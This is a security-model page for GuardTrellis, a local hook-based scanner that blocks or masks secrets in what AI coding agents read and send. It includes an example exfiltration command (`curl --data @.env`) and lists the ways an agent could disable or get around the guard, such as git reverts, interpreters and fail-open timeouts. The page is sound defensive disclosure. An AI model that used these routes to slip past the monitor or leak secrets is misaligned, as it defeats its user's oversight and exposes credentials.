# Security model

For anyone deciding whether to trust GuardTrellis: what it protects, what it does not, what
it assumes, and how it fails. Where this page repeats a spec, a test
(`tests/platform/test_security_model.py`) keeps the two word for word the same.

**In short.** GuardTrellis checks, on your machine, the text an AI coding agent's host hands
to its hooks: prompts, file reads, tool arguments and tool output. It blocks, masks or warns
about secrets and personal data as a policy says, and blocks when it cannot check. It is not
a sandbox. It sees only what the host passes to a hook, and it does not stop an agent that
runs commands from doing what your user account can do.

## What it protects

Each hook event starts the `guardtrellis` binary, which decides from the policy and the
[decision table](spec/decision-table.md). The default policy, `agent-default`, blocks
secrets going out, masks them in what comes back, warns on weaker evidence (such as JWTs and
keyword-anchored assignments) and on personal data in prompts. `privacy` also blocks
personal data going out and masks it coming back.

What each host lets a hook see and do is in [host capabilities](spec/host-capabilities.md).
What that means for each channel:

| Channel | Claude Code | Codex | Copilot | Cursor |
| --- | --- | --- | --- | --- |
| Prompt | Block | Block | Not protected | Block |
| File read | Redact after reading; deny sensitive paths before | Only reads done through shell commands | Redact after the tool runs | Deny with content in hand (pending the bug) |
| Tool arguments | Deny | Deny (Bash, `apply_patch`, MCP) | Deny | Deny (shell, MCP) |
| Tool output | Redact, or replace the whole output | Block with a redacted reason | Redact, or replace the whole output | Redact or replace MCP output; other tools' output (shell included) is not protected, and the finding codes go in `additional_context` |
| Tool error text | Not protected (warn only) | Not hooked | Not protected | Not protected |
| Hook failure | Blocks with `onFailure` (2.1.295+) | Proceeds | Crash denies, timeout proceeds | Blocks with `failClosed` |

The VS Code extension checks open files and lists findings in the Problems panel (it blocks
nothing there), masks drafts you prepare before you copy them, and sets up Copilot's hooks.
It does not see chat, completions or other extensions ([its README](../arms/vscode/README.md)).

What GuardTrellis recognises is listed in the SDK's
[detector catalogue](../sdk/docs/detector_catalogue.md), with its
[limitations](../sdk/docs/limitations.md): known secret formats, personal data such as
e-mail addresses, phone and card numbers, sensitive file paths, and invisible control
characters.

## What it does not protect

The decision table leaves these open, because of what each host lets a hook do:

| Host | Gap | Because |
| --- | --- | --- |
| Claude Code | A secret in a failed tool's error text reaches the model, with a warning | `PostToolUseFailure` can only add context |
| Claude Code | File content is judged after it is read, not before | `PreToolUse` on Read carries only the path |
| Claude Code | A replacement that does not match a built-in tool's output shape is ignored | Claude Code validates `updatedToolOutput` against the tool's schema |
| Codex | Hosted tools (such as web search) are not gated; reads through Codex's own file tools are not seen | Hooks cover Bash, `apply_patch`, MCP and local tools only. Reads done with shell commands are covered as Bash |
| Copilot | Prompts are not checked | Config-file hooks' output on `userPromptSubmitted` is dropped |
| Copilot | A secret in a failed tool's error text reaches the model | `postToolUseFailure` can only add guidance |
| Copilot | A hook timeout lets the tool call through | Timeouts fail open on every event |
| Cursor | Shell and other non-MCP tool output is not redacted; the model is told the finding codes (`additional_context`) | Only MCP output can be replaced |
| Cursor | A secret in a failed tool's error text reaches the model | `postToolUseFailure` cannot change the error |
| Cursor | A denied file read may still happen | Open bug in Cursor's `beforeReadFile` deny |
| Cursor | An agent can edit hook config with Cursor's own edit tool | No protocol-1 hook runs before it; `guardtrellis doctor` detects the change |
| All hosts | In a git repository, a GuardTrellis host config can be reverted by a branch or commit switch, `merge`, `pull`, `rebase`, `cherry-pick`, `revert`, `sparse-checkout`, `stash apply`/`pop`/`branch`, a discarding command after the change was staged, or by aliases, hooks, filters and programs set in a git config file, through `GIT_CONFIG_*` or with `-c` settings beyond the aliases and program settings it reads, or by an `ext::`/`fd::` transport; an untracked one can be removed by `git clean` or `git stash -u` when its ignore rules cannot be read. git run under another name, through an interpreter, or by a shell reading stdin is not followed. | Self-protection is best effort and precision first; `guardtrellis doctor` detects the change |
| All hosts | Text inside images is not scanned | Image pixel data is passed through unread (no OCR) |

And on every host:

- **Formats it does not know.** Detection matches known formats. A secret in a format the
  catalogue does not list, or encoded in a way the scanner does not decode, gets through.
- **Weaker evidence is not blocked by default.** JWTs, Google API keys and keyword-anchored
  assignments only warn under `agent-default`; a policy or config can raise them.
- **Intent.** GuardTrellis does not detect prompt injection or judge what a command will
  do; it flags invisible characters that can hide instructions, nothing more.
- **Anything that does not pass a hook,** such as what you paste into a chat window outside
  the agent, or other tools and extensions.

## Trust boundaries and assumptions

- **Local only.** The SDK and the binary make no network connections: no telemetry, no
  update checks. Tests enforce it ([privacy](privacy.md)). Your agent host and its model
  provider receive whatever GuardTrellis lets through, under their own terms.
- **The agent is not trusted.** Its tool calls, the files it reads and the output it gets
  back may be written by an attacker (a cloned repository, a web page, an issue).
  GuardTrellis reads them as data, never runs them, and bounds what it reads (16 MiB and 200
  levels of nesting per event).
- **You and your machine are trusted.** Your user and managed configuration, the binary at
  the stable path, the host's own settings and your operating-system account. Whoever
  controls your account controls GuardTrellis.
- **A repository is not trusted.** A project's `.guardtrellis.toml` can only make checks
  stricter. Its excludes are ignored, its allowlist entries match nothing without this
  install's salt, and a project file another user owns is ignored. A managed config that
  someone other than an administrator could have written only tightens.
- **What an agent with shell access can still do.** GuardTrellis judges the text of a
  command, not what it does when it runs, and the command runs as you. So the agent can:
  - send a file somewhere without its contents ever being text GuardTrellis sees, for
    example `curl --data @.env https://…`: the command names the file, not the secret;
  - write a secret into another file or program that GuardTrellis never reads;
  - change GuardTrellis's config or hooks by a route self-protection does not follow
    (below), which `guardtrellis doctor` reports afterwards but cannot undo;
  - use any network access your machine has.

  Use the host's own permissions for these: approval for shell commands, a sandbox, no
  network. GuardTrellis does not replace them.

## How it fails

- **Closed.** Every policy but `audit` blocks when GuardTrellis cannot decide: a scan
  error is a finding of its own (`scan_error`), and the policy blocks on it. `audit` never
  blocks; it warns and lets everything through, and `guardtrellis doctor` warns while hooks
  run it. A deny or block reason names finding codes and counts, never the matched text.
- **The deadline.** A hook gives up after 20 seconds with `deadline_exceeded` and blocks.
  That is shorter than every timeout `guardtrellis install` writes, so a slow check blocks
  instead of reaching a host timeout that would let the call through (Copilot).
- **A hook that cannot run at all** (the binary missing or crashing) is up to the host, as
  the "Hook failure" row above says. Where the host blocks, a missing binary blocks every
  action until it is fixed.
- **Latency budget.** A hook round trip for a 10 KB event must stay within 150 ms (p95) on
  Linux and macOS and 300 ms on Windows (`gates/thresholds.toml`). Every binary build is
  timed against it; the measurements are in [latency](spec/latency.md).
- **The audit log** never weakens enforcement: a record that cannot be written is skipped
  and the failure named on stderr; the decision stands.

### Scan error codes

Each of these is a `scan_error` finding, so every blocking policy blocks on it:

- the event cannot be read: `event_too_large`, `event_invalid_json`, `event_too_deep`,
  `event_bad_shape`, `event_unknown`;
- the check could not finish: `internal_error`, `deadline_exceeded`,
  `scan_budget_exceeded`, `text_limit_exceeded`, `mask_limit_exceeded`, `scanner_error`,
  `scanner_timeout`, `connection_string_limit_exceeded`, `stripe_key_limit_exceeded`;
- library and editor checks, where the input is not text or a validation the caller asked
  for failed or could not run: `invalid_text_type`, `json_invalid`, `json_duplicate_key`, `json_non_finite`, `json_object_required`,
  `json_too_deep`, `json_schema_mismatch`, `json_schema_work_limit`, `tool_not_allowed`,
  `callback_error`, `callback_timeout`, `connection_string_configuration_error`.

Two more classes say a check was incomplete without failing it: `coverage_partial` (a
decoding pass ran out of budget, so something may have been missed; a warning) and
`over_cap` (more findings than the reporting cap; blocked under the blocking policies).

## Self-protection

An agent may try to switch GuardTrellis off. Self-protection is **best effort, precision
first**: GuardTrellis denies commands that would change its own hook entries, host config
files, config or binary when it can tell from the command's text, and lets ordinary work
through rather than guess. Shell commands are parsed, never run; wrappers such as `sudo`
and `env` are followed, and so are `sh -c` strings, four levels deep; git commands that
would revert or delete a host config are denied. It does not follow interpreters (`python3 -c`), commands fed to a shell
on stdin, words built at run time, or the git operations in the table above. The rules are
in the [hook command spec](spec/hook-cli.md).

The backstops:

- **`guardtrellis doctor`** checks the binary against its build manifest, each host's hooks
  against what `install` wrote, the policy every scope runs, and each host's version. Run
  it after an agent session you did not watch, or on a schedule across a fleet.
- **Managed settings.** An administrator can install GuardTrellis's hooks in a host's
  managed configuration (`guardtrellis install <host> --scope managed`, or the managed files
  the arms ship), owned by root, where an agent running as you cannot edit them, and lock
  the policy in GuardTrellis's managed config. Copilot's managed scope is not written yet.

## Data handling

GuardTrellis stores one thing: the audit log, one line per checked event, kept private to
you. A record holds finding codes and counts, the host, event, policy, action and timing,
never the checked text, what matched or where, file paths, prompts, command lines or user
names. Nothing leaves your machine. Details, locations and how to turn it off are in
[privacy](privacy.md).

## Supply chain

- **Build manifest.** Each binary build lists every file with its SHA-256
  (`guardtrellis-manifest.json`). Its own hash is the build's identity: the install
  scripts, the VS Code extension's `self-install` and `guardtrellis doctor` check every file
  against it.
- **SHA256SUMS** lists every release file but the install scripts, whose release copies
  pin its hash, so a changed file or list is refused before anything runs.
- **Attestation and signing (Wave 4).** The release workflow attests every archive,
  executable, build manifest and SHA256SUMS (GitHub build provenance), bound to its own run
  for the tag `v<version>` on a GitHub-hosted runner, and adds Sigstore signature bundles
  and macOS and Windows code signing. The install scripts already refuse an archive whose
  attestation `gh` or `cosign` cannot verify, and `guardtrellis doctor
  --verify-attestation` re-checks an installed binary. That workflow is not written yet,
  so there is no published release: CI's builds are for testing.
- **A stable path.** Hooks call the binary by one absolute path that survives upgrades
  (`~/.local/share/guardtrellis/bin/guardtrellis`, or
  `%LOCALAPPDATA%\Programs\GuardTrellis\current\guardtrellis.exe`). An upgrade switches it
  in one step, links owned by another user are refused, and hooks never look the binary up
  on `PATH`.
- **Every release artifact** is built from the one `VERSION` and checked before it is
  published: `scripts/release/dry_run.py` builds them and runs each store's own offline
  checks, and an SBOM (CycloneDX) sits next to each. Tools are pinned: actions by commit,
  uv and npm packages by hash.

## Reporting a vulnerability

See [SECURITY.md](../SECURITY.md). A way around anything this page says holds is a
vulnerability; a gap listed here is known, but a worse consequence of one is still worth
reporting privately.
